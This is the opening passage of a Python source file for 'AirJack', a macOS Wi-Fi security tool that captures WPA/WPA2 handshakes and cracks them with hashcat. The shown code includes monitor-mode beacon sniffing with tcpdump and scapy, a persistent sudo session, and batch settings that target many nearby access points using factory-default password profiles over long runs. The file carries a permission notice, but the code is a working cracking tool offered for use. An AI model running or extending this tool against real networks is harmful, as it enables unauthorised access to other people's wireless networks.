#!/usr/bin/env python3
"""
AirJack — Wi-Fi security testing tool for macOS.

Workflow
--------
1. Request CoreLocation permission (required to read BSSIDs on macOS 14+).
2. Scan nearby networks via CoreWLAN and present an interactive selection table.
3. Disassociate from the current network, tune the interface to the target channel.
4. Launch AirSnare (capture backend) via sudo to capture a WPA/WPA2 handshake.
5. Convert the pcap to hashcat-22000 format with hcxpcapngtool.
6. Run hashcat for dictionary, brute-force or manual cracking.
7. Optionally clean up sensitive capture files.

Platform requirements
---------------------
macOS 14 (Sonoma) or later — uses CoreWLAN and CoreLocation.
Python 3.8+ (uses walrus operator style; f-strings since 3.6).

macOS-version notes
-------------------
• macOS 14 / 15: CoreWLAN stable; Location Services changes on 15+ may cause
  BSSID:None for networks if the calling process is not /usr/bin/python3 (see
  the venv warning emitted at startup).
• macOS 26+: airport utility expected to be removed; CoreWLAN API changes
  possible. The code guards against both by using CoreWLAN as the primary path
  and airport only as a fallback.
• Apple Silicon (arm64): pcap_inject() is not supported on the built-in Wi-Fi
  adapter — deauthentication (active mode) will fail. Use passive mode (-n) or
  an external USB adapter.

External tools required
-----------------------
  airsnare        WPA handshake capture  (brew tap rtulke/airsnare && brew install airsnare)
  hcxpcapngtool   pcap → hashcat format  (brew install hcxtools)
  hashcat         WPA cracking           (brew install hashcat)

Legal notice
------------
For educational purposes and security testing of networks you own or have
explicit written permission to test. Unauthorized access is illegal.
"""

import queue
import select
import signal
import subprocess
import re
import argparse
from contextlib import ExitStack
import os
import sys
import logging
import math
import configparser
import shutil
import platform
import threading
import time
import json
import tempfile
from pathlib import Path
from offline_jobs import (
    STATE_VERSION, CheckpointRunner, OfflineScheduler, ProfileScheduler, RunDirectoryLock,
    TaskOutcome, atomic_json, confined_artifact_path, file_fingerprint, load_run_state,
    recover_orphan, resolve_resume_directory, prepare_ap_recapture,
)
from candidate_profiles import PROFILE_ID, FACTORY_FORMATS, prepare_profile
from recovery_results import read_recoveries, format_recoveries, write_recovery_summary
from os.path import expanduser, join, exists, dirname, abspath
from time import sleep
from typing import List, Dict, Tuple, Optional, Any, Union, Callable

BASE_DIR = dirname(abspath(__file__))

try:
    import CoreWLAN
    import CoreLocation
    from Foundation import NSObject, NSRunLoop, NSDate
    from prettytable import PrettyTable
    from pyfiglet import Figlet
except ImportError as e:
    print(f"Error: Missing required dependency: {e}")
    print("\n=== Troubleshooting Guide ===")

    if "CoreWLAN" in str(e) or "CoreLocation" in str(e):
        print("\nCoreWLAN and CoreLocation are macOS system frameworks.")
        print("They cannot be installed via pip.")
        print("\nPossible causes:")
        print("1. You are using a non-system Python (e.g., from python.org or Homebrew)")
        print("2. You are not running on macOS")
        print("\nSolution:")
        print("- Use the system Python: /usr/bin/python3")
        print("- Or install PyObjC to access macOS frameworks:")
        print("  pip3 install pyobjc-framework-CoreWLAN pyobjc-framework-CoreLocation")
        print("\nExample:")
        print("  /usr/bin/python3 -m pip install prettytable pyfiglet")
        print("  /usr/bin/python3 airjack.py")
    else:
        print("\nPlease install required packages with:")
        print("  pip3 install prettytable pyfiglet")

    sys.exit(1)


class _AirJackLocationDelegate(NSObject):
    """Minimal CLLocationManager delegate.

    CoreLocation only surfaces the permission prompt and registers the process
    in the Location Services list when a delegate is set *and* the owning
    thread's run loop is being serviced. The callback body can stay empty — its
    mere presence, combined with a running run loop (see
    request_location_permission), is what lets macOS present the prompt and
    create the Location Services entry. Without this, requestWhenInUse...
    returns silently and nothing ever appears (issue #11).
    """

    def locationManagerDidChangeAuthorization_(self, manager):
        pass


# ---------------------------------------------------------------------------
# macOS 15+/26 BSSID recovery via monitor mode
# ---------------------------------------------------------------------------
# On macOS 15 (Sequoia) and 26 (Tahoe) CoreWLAN redacts CWNetwork.bssid() to
# None for command-line processes even when Location Services report the
# process as authorized: BSSID exposure is additionally gated behind a real,
# signed .app bundle, which a terminal-launched script can never satisfy. SSID,
# RSSI and channel still come through — only the BSSID is stripped.
#
# We recover the BSSIDs the way any passive scanner does: put the Wi-Fi card
# into monitor mode (RFMON) with tcpdump, hop across the channels CoreWLAN
# already reported as in use, and read the BSSID straight out of the 802.11
# beacon / probe-response headers. This path does not touch Location Services.
# It needs root (RFMON + channel tuning), so the unprivileged main process
# re-invokes this file under `sudo ... --mon-bssid-scan` and reads back a JSON
# list of {bssid, ssid, channel}. See WiFiCracker._recover_bssids_via_monitor.

def _freq_to_channel(freq):
    """Map a radiotap channel frequency in MHz to an 802.11 channel number."""
    if not freq:
        return None
    if 2412 <= freq <= 2472:
        return (freq - 2407) // 5
    if freq == 2484:
        return 14
    if 5000 <= freq <= 5900:
        return (freq - 5000) // 5
    if 5955 <= freq <= 7115:            # 6 GHz (Wi-Fi 6E)
        return (freq - 5950) // 5
    return None


def _parse_beacon(pkt):
    """Extract (bssid, ssid_or_None, channel_or_None, rssi_or_None) from a frame.

    Returns None if the frame carries no usable BSSID.
    """
    from scapy.layers.dot11 import Dot11, Dot11Elt, RadioTap
    # Drop frames the radio flagged with a bad FCS: they parse into garbage
    # (bogus BSSIDs / oversized SSID elements) and pollute the results.
    try:
        rt = pkt.getlayer(RadioTap)
        flags = getattr(rt, "Flags", None)
        if flags is not None and ("BadFCS" in flags or int(flags) & 0x40):
            return None
    except Exception:
        pass

    d = pkt.getlayer(Dot11)
    if d is None or not d.addr3:
        return None
    bssid = d.addr3.lower()
    if bssid in ("ff:ff:ff:ff:ff:ff", "00:00:00:00:00:00"):
        return None
    ssid = None
    channel = None
    el = pkt.getlayer(Dot11Elt)
    while isinstance(el, Dot11Elt):
        if el.ID == 0 and ssid is None:                 # SSID element
            raw = bytes(el.info)
            if len(raw) > 32:                           # malformed IE (spec max 32)
                return None
            if raw and any(b != 0 for b in raw):        # skip hidden (all-null)
                try:
                    ssid = raw.decode("utf-8", "replace")
                except Exception:
                    ssid = None
        elif el.ID == 3 and len(el.info) >= 1:          # DS Parameter Set
            channel = el.info[0]
        elif el.ID == 61 and len(el.info) >= 1 and channel is None:  # HT Operation
            channel = el.info[0]
        el = el.payload.getlayer(Dot11Elt)
    if channel is None:
        try:
            channel = _freq_to_channel(getattr(pkt.getlayer(RadioTap), "ChannelFrequency", None))
        except Exception:
            channel = None
    rssi = None
    try:
        sig = getattr(pkt.getlayer(RadioTap), "dBm_AntSignal", None)
        if sig is not None:
            rssi = int(sig)
    except Exception:
        rssi = None
    return bssid, ssid, channel, rssi


def monitor_bssid_scan(interface="en0", channels=None, dwell=0.5, rounds=2,
                       max_seconds=45):
    """Recover BSSIDs via RFMON. MUST run as root. Returns [{bssid,ssid,channel}].

    Args:
        interface:  Wi-Fi interface (e.g. "en0").
        channels:   list of channel numbers to hop; if empty, discovered via a
                    CoreWLAN scan and then a sensible default set.
        dwell:      seconds to linger on each channel per pass.
        rounds:     number of passes over the channel list.
        max_seconds: hard cap on the capture phase.
    """
    client = CoreWLAN.CWWiFiClient.sharedWiFiClient()
    iface = client.interfaceWithName_(interface) or client.interface()
    if iface is None:
        return []

    if not channels:
        scan, _err = iface.scanForNetworksWithName_error_(None, None)
        seen = set()
        for n in (scan or []):
            cw = n.wlanChannel()
            if cw:
                seen.add(cw.channelNumber())
        channels = sorted(seen) or [1, 6, 11, 36, 40, 44, 48, 149, 153, 157, 161]

    # Resolve channel numbers to CWChannel objects (one per number, first wins).
    by_num = {}
    for cw in (iface.supportedWLANChannels() or []):
        num = cw.channelNumber()
        if num in channels and num not in by_num:
            by_num[num] = cw
    targets = [by_num[n] for n in channels if n in by_num]
    if not targets:
        return []

    # Create the capture file securely: root writes to it via tcpdump -w, so a
    # predictable mktemp() path in world-writable /tmp is a symlink/TOCTOU risk.
    fd, pcap = tempfile.mkstemp(suffix=".pcap", dir="/tmp")
    os.close(fd)
    proc = subprocess.Popen(
        ["/usr/sbin/tcpdump", "-I", "-i", interface, "-y", "IEEE802_11_RADIO",
         "-w", pcap, "-U", "-s", "512"],
        stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    time.sleep(1.2)
    if proc.poll() is not None:                 # tcpdump failed to enter RFMON
        try:
            os.unlink(pcap)
        except OSError:
            pass
        return []

    # Free the card only now that RFMON is confirmed up, so a doomed attempt
    # (e.g. no BPF access) does not needlessly drop the user's Wi-Fi.
    try:
        iface.disassociate()
    except Exception:
        pass

    start = time.time()
    try:
        for _ in range(rounds):
            for cw in targets:
                iface.setWLANChannel_error_(cw, None)
                time.sleep(dwell)
                if time.time() - start > max_seconds:
                    raise TimeoutError
    except TimeoutError:
        pass
    finally:
        proc.send_signal(signal.SIGINT)
        try:
            proc.wait(timeout=5)
        except Exception:
            proc.kill()

    from scapy.all import rdpcap
    from scapy.layers.dot11 import Dot11Beacon, Dot11ProbeResp
    try:
        pkts = rdpcap(pcap)
    except Exception:
        pkts = []
    finally:
        try:
            os.unlink(pcap)
        except Exception:
            pass

    found = {}
    for p in pkts:
        if not (p.haslayer(Dot11Beacon) or p.haslayer(Dot11ProbeResp)):
            continue
        parsed = _parse_beacon(p)
        if not parsed:
            continue
        bssid, ssid, channel, rssi = parsed
        e = found.get(bssid)
        if e is None:
            e = {"bssid": bssid, "ssid": ssid, "channel": channel,
                 "rssi": rssi, "count": 0}
            found[bssid] = e
        e["count"] += 1
        if ssid and not e["ssid"]:
            e["ssid"] = ssid
        if channel and not e["channel"]:
            e["channel"] = channel
        if rssi is not None and (e["rssi"] is None or rssi > e["rssi"]):
            e["rssi"] = rssi          # keep the strongest sample
    return list(found.values())


def _run_mon_bssid_scan_cli(args):
    """Internal subcommand: run monitor_bssid_scan and print a single JSON line.

    Everything else must stay off stdout so the parent can json.loads() it.
    """
    interface = args.interface or "en0"
    channels = None
    if args.mon_channels:
        try:
            channels = [int(x) for x in args.mon_channels.split(",") if x.strip()]
        except ValueError:
            channels = None
    try:
        results = monitor_bssid_scan(interface=interface, channels=channels)
        print(json.dumps({"ok": True, "bssids": results}))
        return 0
    except Exception as e:
        print(json.dumps({"ok": False, "error": str(e), "bssids": []}))
        return 1


# --- macOS 15+ Virtual Environment Warning ---
def check_macos_venv_issue():
    """Check if running in venv on macOS 15+ and warn user."""
    # Never prompt during the internal, sudo-reinvoked monitor-mode subcommand:
    # its stdout must stay a single JSON line and it must not block on input().
    if '--mon-bssid-scan' in sys.argv:
        return
    # Check if we're on macOS
    if platform.system() != 'Darwin':
        return

    # Check macOS version
    try:
        macos_version = platform.mac_ver()[0]
        major_version = int(macos_version.split('.')[0])

        # macOS 15+ (Sequoia)
        if major_version >= 15:
            # Check if running in virtual environment
            in_venv = hasattr(sys, 'real_prefix') or (
                hasattr(sys, 'base_prefix') and sys.base_prefix != sys.prefix
            )

            if in_venv:
                print("\n" + "="*70)
                print("⚠️  WARNING: Virtual Environment on macOS 15+ Detected")
                print("="*70)
                print("\nmacOS 15+ has Location Services issues with virtual environments.")
                print("You may see 'BSSID: None' for all networks.\n")
                print("RECOMMENDED: Use system Python instead:")
                print(f"  /usr/bin/python3 {' '.join(sys.argv)}")
                print("\nPress Enter to continue anyway, or Ctrl+C to abort...")
                print("="*70 + "\n")

                try:
                    input()
                except KeyboardInterrupt:
                    print("\nAborted by user.")
                    sys.exit(0)
    except Exception:
        # If we can't determine version, skip warning
        pass


# --- Tool Path Detection Helpers ---

def find_tool_path(tool_name: str, manual_locations: List[str] = None) -> Optional[str]:
    """
    Smart detection for external tool paths.

    Checks in order:
    1. System PATH (via which/shutil.which) - Homebrew installations
    2. Manual build locations (~/tool_name/...)
    3. Common macOS locations

    Args:
        tool_name: Name of the tool (e.g., 'hashcat', 'airsnare')
        manual_locations: Optional list of additional paths to check

    Returns:
        Full path to tool if found, None otherwise
    """
    # 1. Check system PATH first (Homebrew installations)
    path_result = shutil.which(tool_name)
    if path_result and os.path.isfile(path_result) and os.access(path_result, os.X_OK):
        return path_result

    # 2. Check manual build locations
    manual_paths = manual_locations or []

    # Add common manual build locations
    if tool_name == 'hashcat':
        manual_paths.extend([
            join(expanduser('~'), 'hashcat', 'hashcat'),
            join(expanduser('~'), 'hashcat', 'bin', 'hashcat'),
            '/usr/local/bin/hashcat',
        ])
    elif tool_name == 'airsnare':
        manual_paths.extend([
            join(expanduser('~'), 'airsnare', 'build', 'airsnare'),
            join(expanduser('~'), 'airsnare', 'src', 'airsnare'),
            join(expanduser('~'), 'airsnare', 'airsnare'),
            '/usr/local/bin/airsnare',
        ])
    elif tool_name == 'zizzania':
        manual_paths.extend([
            join(expanduser('~'), 'zizzania', 'src', 'zizzania'),
            '/usr/local/bin/zizzania',
        ])
    elif tool_name == 'hcxpcapngtool':
        manual_paths.extend([
            '/usr/local/bin/hcxpcapngtool',
        ])

    # 3. Check each manual location
    for path in manual_paths:
        if os.path.isfile(path) and os.access(path, os.X_OK):
            return path

    # 4. Common Homebrew locations (fallback if shutil.which didn't find it)
    homebrew_locations = [
        '/opt/homebrew/bin',  # Apple Silicon
        '/usr/local/bin',     # Intel Mac
    ]

    for brew_dir in homebrew_locations:
        full_path = join(brew_dir, tool_name)
        if os.path.isfile(full_path) and os.access(full_path, os.X_OK):
            return full_path

    return None


def detect_wifi_interface_mac() -> Optional[str]:
    """Detect a usable Wi-Fi interface on macOS."""
    # Prefer CoreWLAN
    try:
        if platform.system() == "Darwin":
            client = CoreWLAN.CWWiFiClient.sharedWiFiClient()
            iface = client.interface()
            if iface and iface.interfaceName():
                return str(iface.interfaceName())
    except Exception:
        pass

    # Fallback: networksetup parsing
    try:
        output = subprocess.check_output(
            ["networksetup", "-listallhardwareports"], text=True
        )
        lines = output.splitlines()
        for i, line in enumerate(lines):
            if "Hardware Port: Wi-Fi" in line or "Hardware Port: AirPort" in line:
                # Next line typically: Device: en0
                if i + 1 < len(lines) and "Device:" in lines[i + 1]:
                    return lines[i + 1].split("Device:")[-1].strip()
    except Exception:
        pass

    # Fallback: common defaults
    for candidate in ("en0", "en1"):
        try:
            subprocess.check_call(["ifconfig", candidate], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            return candidate
        except Exception:
            continue
    return None


def list_wifi_interfaces_mac() -> List[str]:
    """List Wi-Fi-capable interfaces on macOS."""
    interfaces = []
    try:
        output = subprocess.check_output(
            ["networksetup", "-listallhardwareports"], text=True
        )
        lines = output.splitlines()
        for i, line in enumerate(lines):
            if "Hardware Port: Wi-Fi" in line or "Hardware Port: AirPort" in line:
                if i + 1 < len(lines) and "Device:" in lines[i + 1]:
                    iface = lines[i + 1].split("Device:")[-1].strip()
                    interfaces.append(iface)
    except Exception:
        pass
    # Fallback: probe common names
    for candidate in ("en0", "en1"):
        if candidate not in interfaces:
            try:
                subprocess.check_call(["ifconfig", candidate], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
                interfaces.append(candidate)
            except Exception:
                continue
    return interfaces


def is_executable(path: str) -> bool:
    return path is not None and os.path.isfile(path) and os.access(path, os.X_OK)


def get_default_tool_paths() -> Dict[str, str]:
    """
    Get default paths for all required tools.

    Returns:
        Dictionary with detected or default paths for each tool
    """
    paths = {}

    # Detect hashcat
    hashcat_path = find_tool_path('hashcat')
    paths['hashcat_path'] = hashcat_path or join(expanduser('~'), 'hashcat', 'hashcat')

    # Detect capture backends
    zizzania_path = find_tool_path('zizzania', manual_locations=[
        join(BASE_DIR, 'zizzania', 'src', 'zizzania')
    ])
    airsnare_path = find_tool_path('airsnare', manual_locations=[
        join(BASE_DIR, 'airsnare', 'src', 'airsnare')
    ])

    paths['zizzania_path'] = zizzania_path or join(expanduser('~'), 'zizzania', 'src', 'zizzania')
    paths['airsnare_path'] = airsnare_path or join(expanduser('~'), 'airsnare', 'src', 'airsnare')

    return paths


class SudoSession:
    """Authenticate once and renew the current terminal's sudo credentials."""

    REFRESH_INTERVAL = 30

    def __init__(self, logger):
        self.log = logger
        self.stop_event = threading.Event()
        self.thread = None
        self.error = None

    def ensure(self) -> bool:
        if self.error:
            self.log.error(self.error)
            return False
        if self.thread is not None:
            return self._refresh()

        self.log.info("Authenticating sudo once for this run...")
        try:
            result = subprocess.run(['sudo', '-v'])
        except OSError as error:
            self.error = f"Could not start sudo: {error}"
            self.log.error(self.error)
            return False
        if result.returncode != 0:
            self.error = "sudo authentication failed."
            self.log.error(self.error)
            return False

        self.thread = threading.Thread(target=self._keep_alive, daemon=True)
        self.thread.start()
        return True

    def _refresh(self) -> bool:
        try:
            result = subprocess.run(
                ['sudo', '-n', '-v'], stdout=subprocess.DEVNULL,
                stderr=subprocess.PIPE, text=True, timeout=10,
            )
            if result.returncode != 0:
                detail = (result.stderr or '').strip()
                self.error = f"sudo credentials could not be renewed: {detail}"
        except (OSError, subprocess.TimeoutExpired) as error:
            self.error = f"sudo credential renewal failed: {error}"
        if self.error:
            self.log.error(self.error)
            self.stop_event.set()
            return False
        return True

    def _keep_alive(self):
        while not self.stop_event.wait(self.REFRESH_INTERVAL):
            if not self._refresh():
                break

    def close(self):
        self.stop_event.set()
        if self.thread is not None:
            self.thread.join(timeout=12)


def parse_bssid(value: str) -> str:
    normalized = value.lower().replace('-', ':')
    if not re.fullmatch(r'(?:[0-9a-f]{2}:){5}[0-9a-f]{2}', normalized):
        raise argparse.ArgumentTypeError(f"Invalid BSSID: {value}")
    return normalized


def parse_factory_profile(value: str) -> str:
    bssid, separator, name = value.partition('=')
    if not separator or name not in FACTORY_FORMATS:
        raise argparse.ArgumentTypeError('Factory profile must be BSSID=' + '|'.join(FACTORY_FORMATS))
    return parse_bssid(bssid) + '=' + name


def positive_seconds(value: str) -> int:
    seconds = int(value)
    if seconds <= 0:
        raise argparse.ArgumentTypeError("Timeout must be greater than zero")
    return seconds


def nonnegative_rounds(value: str) -> int:
    rounds = int(value)
    if rounds < 0:
        raise argparse.ArgumentTypeError("Rounds must be zero or greater")
    return rounds


def positive_hours(value: str) -> float:
    hours = float(value)
    if not math.isfinite(hours * 3600) or hours <= 0:
        raise argparse.ArgumentTypeError("Run hours must be a finite value greater than zero")
    return hours


class ConfigManager:
    """Manages configuration file operations."""
    
    DEFAULT_USER_CONFIG = "~/.airjack.conf"
    DEFAULT_SYSTEM_CONFIG = "/etc/airjack.conf"
    
    def __init__(self):
        """Initialize the config manager."""
        self.config = configparser.ConfigParser()
        
    def create_default_config(self, config_path: str) -> bool:
        """Create a default configuration file.

        Args:
            config_path: Path where to create the config file

        Returns:
            bool: True if successful, False otherwise
        """
        config_path = os.path.expanduser(config_path)

        # Detect tool paths intelligently
        detected_paths = get_default_tool_paths()

        # Create default config
        self.config["General"] = {
            "capture_file": "capture.pcap",
            "hashcat_file": "capture.hc22000",
            "auth_timeout": "60",
            "capture_timeout": "600",
            "rounds": "0",
            "run_hours": "24",
            "cleanup": "false",
        }

        # Use detected paths (Homebrew-first, then manual build fallback)
        self.config["Paths"] = {
            "hashcat_path": detected_paths['hashcat_path'],
            "airsnare_path": detected_paths['airsnare_path'],
            "zizzania_path": detected_paths['zizzania_path'],
            "capture_tool": "airsnare" if find_tool_path('airsnare') else "zizzania",
        }
        
        self.config["Defaults"] = {
            "interface": "",
            "deauth": "false",
            "optimize": "false",
            "verbose": "false",
        }
        
        # dirname("filename") returns "" when no directory component is given.
        # os.makedirs("") raises FileNotFoundError, so fall back to "." (CWD).
        config_dir = dirname(config_path) or '.'
        os.makedirs(config_dir, exist_ok=True)
        
        # Write config
        try:
            with open(config_path, 'w') as configfile:
                self.config.write(configfile)
            return True
        except Exception as e:
            print(f"Error creating config file: {e}")
            return False
    
    def load_config(self, config_path: Optional[str] = None) -> Dict[str, Any]:
        """Load configuration from file.
        
        Args:
            config_path: Path to config file or None to use default locations
            
        Returns:
            dict: Configuration as a dictionary
        """
        config_dict = {}
        config_loaded = False
        
        # Try specified config path if provided
        if config_path:
            expanded_path = os.path.expanduser(config_path)
            if os.path.exists(expanded_path):
                try:
                    self.config.read(expanded_path)
                    config_loaded = True
                except Exception as e:
                    print(f"Error loading config from {expanded_path}: {e}")
        
        # Try default locations if no config loaded yet
        if not config_loaded and not config_path:
            user_config = os.path.expanduser(self.DEFAULT_USER_CONFIG)
            system_config = self.DEFAULT_SYSTEM_CONFIG
            
            config_files = []
            if os.path.exists(system_config):
                config_files.append(system_config)
            if os.path.exists(user_config):
                config_files.append(user_config)
                
            if config_files:
                self.config.read(config_files)
                config_loaded = True
        
        # Convert config to dictionary
        if config_loaded:
            for section in self.config.sections():
                for key, value in self.config[section].items():
                    config_dict[key] = value
        
        return config_dict


class WiFiCracker:
    """Main class for WiFi security testing functionality."""
    
    def __init__(self, args: argparse.Namespace):
        """Initialize the WiFi cracker with command-line arguments.
        
        Args:
            args: Command-line arguments parsed by argparse
        """
        self.args = args
        self.args.offline = getattr(args, 'offline', False)
        self.args.recapture = list(dict.fromkeys(getattr(args, 'recapture', None) or []))
        if self.args.offline and self.args.recapture:
            raise ValueError('--recapture cannot be combined with --offline')
        if (self.args.offline or self.args.recapture) and getattr(args, 'resume', None) is None:
            args.resume = 'latest'
        self.resume_document = None
        self._explicit_batch = getattr(args, 'batch', None) is not None
        self._explicit_digit_limits = any(getattr(args, key, None) is not None
                                          for key in ('fallback_min_digits', 'fallback_max_digits'))
        if getattr(args, 'resume', None) is not None:
            if args.network_index is not None:
                raise ValueError('--resume cannot be combined with --network-index')
            directory = resolve_resume_directory(args.output_dir, args.resume)
            args.resume = str(directory)
            self.resume_document = load_run_state(directory)
            saved = self.resume_document.get('config', {})
            explicit_cracking = (args.mode is not None or args.offline or args.recapture) and not args.capture_only
            if args.batch is None:
                args.batch = list(saved.get('batch_bssids', []))
            for name in ('mode', 'wordlist', 'pattern', 'capture_tool', 'interface',
                         'capture_timeout', 'handshake_grace', 'exclude_ssid', 'capture_file', 'hashcat_file',
                         'bruteforce_fallback', 'fallback_min_digits',
                         'fallback_max_digits', 'fallback_slice', 'hashcat_virtmulti',
                         'candidate_profile', 'candidate_year', 'factory_profiles'):
                if getattr(args, name, None) is None and name in saved:
                    setattr(args, name, saved[name])
            for name in ('optimize', 'deauth', 'cleanup', 'capture_only'):
                if name == 'capture_only' and explicit_cracking:
                    continue
                if not getattr(args, name, False) and name in saved:
                    setattr(args, name, saved[name])
            if self.args.recapture:
                known = {row.get('bssid', '').lower() for row in self.resume_document['results']
                         if isinstance(row, dict)}
                missing = set(self.args.recapture) - known
                if missing:
                    raise ValueError('Recapture AP not found in this run: ' + ', '.join(sorted(missing)))
                if args.batch:
                    args.batch = list(dict.fromkeys(list(args.batch) + self.args.recapture))
        self.batch_mode = getattr(args, 'batch', None) is not None
        
        # Load config if specified or available
        self.config_manager = ConfigManager()
        self.config = self.config_manager.load_config(args.config)
        
        # Apply config to args (command line takes precedence)
        self._apply_config_to_args()
        if self.args.offline and (self.args.capture_only or self.args.mode not in (1, 2)):
            raise ValueError('--offline requires dictionary or brute-force mode, without --capture-only')
        
        self.setup_logging()
        self.sudo_session = SudoSession(self.log)
        self.last_hashcat_returncode = None
        self.last_hashcat_outcome = None
        self.batch_directory = None
        self.batch_stop_event = None
        self._save_offline_state = None
        self._active_process = None
        self.offline_scheduler = None
        self.offline_runner = CheckpointRunner(logger=self.log)
        self.setup_tools()
        self.networks = []
        self.saved_ssid = None  # Track disconnected network for reconnection
        self.default_interface = None if self.args.offline else detect_wifi_interface_mac()
        self.resolved_interface = None

        # Initialize CoreWLAN
        self.cwlan_client = None
        self.cwlan_interface = None
        if not self.args.offline and not (self.batch_mode and self.args.dry_run):
            self.cwlan_client = CoreWLAN.CWWiFiClient.sharedWiFiClient()
            self.cwlan_interface = self.cwlan_client.interface()
        
        # Output files (from config or defaults)
        self.capture_file = self.args.capture_file
        self.hashcat_file = self.args.hashcat_file
        
        # Fancy banner
        if not self.args.no_banner:
            f = Figlet(font='big')
            print('\n' + f.renderText('AirJack'))
            print("WiFi Security Testing Tool - For Educational Purposes Only")
            print("WARNING: Only use on networks you own or have permission to test!\n")
            
    def _apply_config_to_args(self):
        """Apply configuration values to args if not specified on command line."""
        # Helper to convert string to boolean
        def str_to_bool(s: str) -> bool:
            return s if isinstance(s, bool) else str(s).lower() in ('true', 'yes', '1', 'on')

        self.args.capture_only = getattr(self.args, 'capture_only', False)
        self.args.output_dir = getattr(self.args, 'output_dir', join(BASE_DIR, 'captures'))
        if getattr(self.args, 'candidate_profile', None) is None:
            self.args.candidate_profile = self.config.get('candidate_profile', 'cn')
        if self.args.candidate_profile not in ('cn', 'legacy'):
            raise ValueError('candidate_profile must be cn or legacy')
        if getattr(self.args, 'candidate_year', None) is None:
            self.args.candidate_year = int(self.config.get('candidate_year', time.localtime().tm_year))
        if not 1900 <= self.args.candidate_year <= 2100:
            raise ValueError('candidate_year must be between 1900 and 2100')
        self.args.reset_offline_progress = getattr(self.args, 'reset_offline_progress', False)
        self.args.factory_profiles = getattr(self.args, 'factory_profiles', None) or []
        self.factory_profiles = {}
        for entry in self.args.factory_profiles:
            bssid, name = parse_factory_profile(entry).split('=', 1)
            self.factory_profiles[bssid] = name
        self.args.exclude_ssid = list(dict.fromkeys(
            ['HUAWEI_WLAN'] + (getattr(self.args, 'exclude_ssid', None) or [])))
        for name, default in (('fallback_min_digits', 8), ('fallback_max_digits', 10),
                              ('fallback_slice', 300), ('hashcat_virtmulti', 1)):
            if getattr(self.args, name, None) is None:
                setattr(self.args, name, int(self.config.get(name, default)))
        if not 8 <= self.args.fallback_min_digits <= self.args.fallback_max_digits <= 63:
            raise ValueError('Fallback digits must satisfy 8 <= minimum <= maximum <= 63')
        if self.args.fallback_slice <= 0:
            raise ValueError('fallback_slice must be greater than zero')
        if self.args.hashcat_virtmulti <= 0:
            raise ValueError('hashcat_virtmulti must be greater than zero')
        if getattr(self.args, 'bruteforce_fallback', None) is None:
            self.args.bruteforce_fallback = str_to_bool(self.config.get('bruteforce_fallback', True))
        if getattr(self.args, 'capture_timeout', None) is None:
            self.args.capture_timeout = int(self.config.get('capture_timeout', 600))
        if self.args.capture_timeout <= 0:
            raise ValueError("capture_timeout must be greater than zero")
        if getattr(self.args, 'rounds', None) is None:
            self.args.rounds = int(self.config.get('rounds', 0))
        if self.args.rounds < 0:
            raise ValueError("rounds must be zero or greater")
        if getattr(self.args, 'run_hours', None) is None:
            self.args.run_hours = float(self.config.get('run_hours', 24))
        if not math.isfinite(self.args.run_hours * 3600) or self.args.run_hours <= 0:
            raise ValueError("run_hours must be a finite value greater than zero")
        if self.batch_mode and not self.args.capture_only:
            if self.args.mode is None:
                self.args.mode = 1
            if self.args.mode == 1 and self.args.candidate_profile == 'cn' and self._explicit_digit_limits:
                raise ValueError('--fallback-min-digits/--fallback-max-digits require --candidate-profile legacy')
            if self.args.mode == 1 and self.args.wordlist is None:
                self.args.wordlist = self.config.get(
                    'wordlist', join(BASE_DIR, 'wordlists', 'wpa-dictionary.txt'))
            if not self.args.dry_run:
                if self.args.mode == 1 and not os.path.isfile(expanduser(self.args.wordlist)):
                    raise ValueError(f"Wordlist not found: {self.args.wordlist}. Supply -w FILE.")
                if self.args.mode == 2 and not self.args.pattern:
                    raise ValueError("Batch brute-force mode requires -p PATTERN.")
        if self.args.wordlist:
            self.args.wordlist = expanduser(self.args.wordlist)
        if self.args.reset_offline_progress and (not self.batch_mode or self.args.capture_only
                                                or self.args.mode != 1 or self.args.candidate_profile != 'cn'):
            raise ValueError('--reset-offline-progress requires batch dictionary mode with the cn profile')

        # Set defaults for required arguments (always needed, even without config)
        if self.args.capture_file is None:
            self.args.capture_file = self.config.get('capture_file', "capture.pcap") if self.config else "capture.pcap"

        if self.args.hashcat_file is None:
            self.args.hashcat_file = self.config.get('hashcat_file', "capture.hc22000") if self.config else "capture.hc22000"

        if self.args.auth_timeout is None:
            if self.config and 'auth_timeout' in self.config:
                self.args.auth_timeout = int(self.config['auth_timeout'])
            else:
                self.args.auth_timeout = 60  # Default timeout

        # Only apply config if available
        if self.config:
                
            if self.args.hashcat_path is None:
                self.args.hashcat_path = self.config.get('hashcat_path', None)

            if self.args.airsnare_path is None:
                self.args.airsnare_path = self.config.get('airsnare_path', None)

            if self.args.zizzania_path is None:
                self.args.zizzania_path = self.config.get('zizzania_path', None)

            if self.args.capture_tool is None:
                self.args.capture_tool = self.config.get('capture_tool', None)

            if self.args.interface is None:
                self.args.interface = self.config.get('interface', None)

            # Boolean flags (only set to True if in config and not set via command line)
            if not self.args.cleanup and 'cleanup' in self.config:
                self.args.cleanup = str_to_bool(self.config['cleanup'])
                
            if not self.args.deauth and 'deauth' in self.config:
                self.args.deauth = str_to_bool(self.config['deauth'])
                
            if not self.args.optimize and 'optimize' in self.config:
                self.args.optimize = str_to_bool(self.config['optimize'])
                
            if not self.args.verbose and 'verbose' in self.config:
                self.args.verbose = str_to_bool(self.config['verbose'])
    
    def setup_logging(self):
        """Configure a named logger for AirJack.

        Uses a dedicated 'airjack' logger (not the root logger) to avoid
        polluting other modules' log output when AirJack is imported as a
        library. Adds a StreamHandler only once to prevent duplicate lines
        if WiFiCracker is instantiated more than once in the same process.
        """
        log_level = logging.DEBUG if self.args.verbose else logging.INFO
        logger = logging.getLogger('airjack')
        logger.setLevel(log_level)
        if not logger.handlers:
            handler = logging.StreamHandler()
            handler.setFormatter(logging.Formatter(
                '%(asctime)s [%(levelname)s] %(message)s',
                datefmt='%Y-%m-%d %H:%M:%S'
            ))
            logger.addHandler(handler)
        self.log = logger
    
    def setup_tools(self):
        """Set up paths to external tools and verify their existence."""
        if self.args.offline:
            self.hashcat_path = (self.args.hashcat_path or find_tool_path('hashcat')
                                 or join(expanduser('~'), 'hashcat', 'hashcat'))
            self.hcxpcapngtool_path = shutil.which('hcxpcapngtool') or 'hcxpcapngtool'
            self.capture_tool = self.args.capture_tool or 'tcpdump'
            self.capture_path = ''
            if not self.args.dry_run and not exists(self.hashcat_path) and not self.args.ignore_missing:
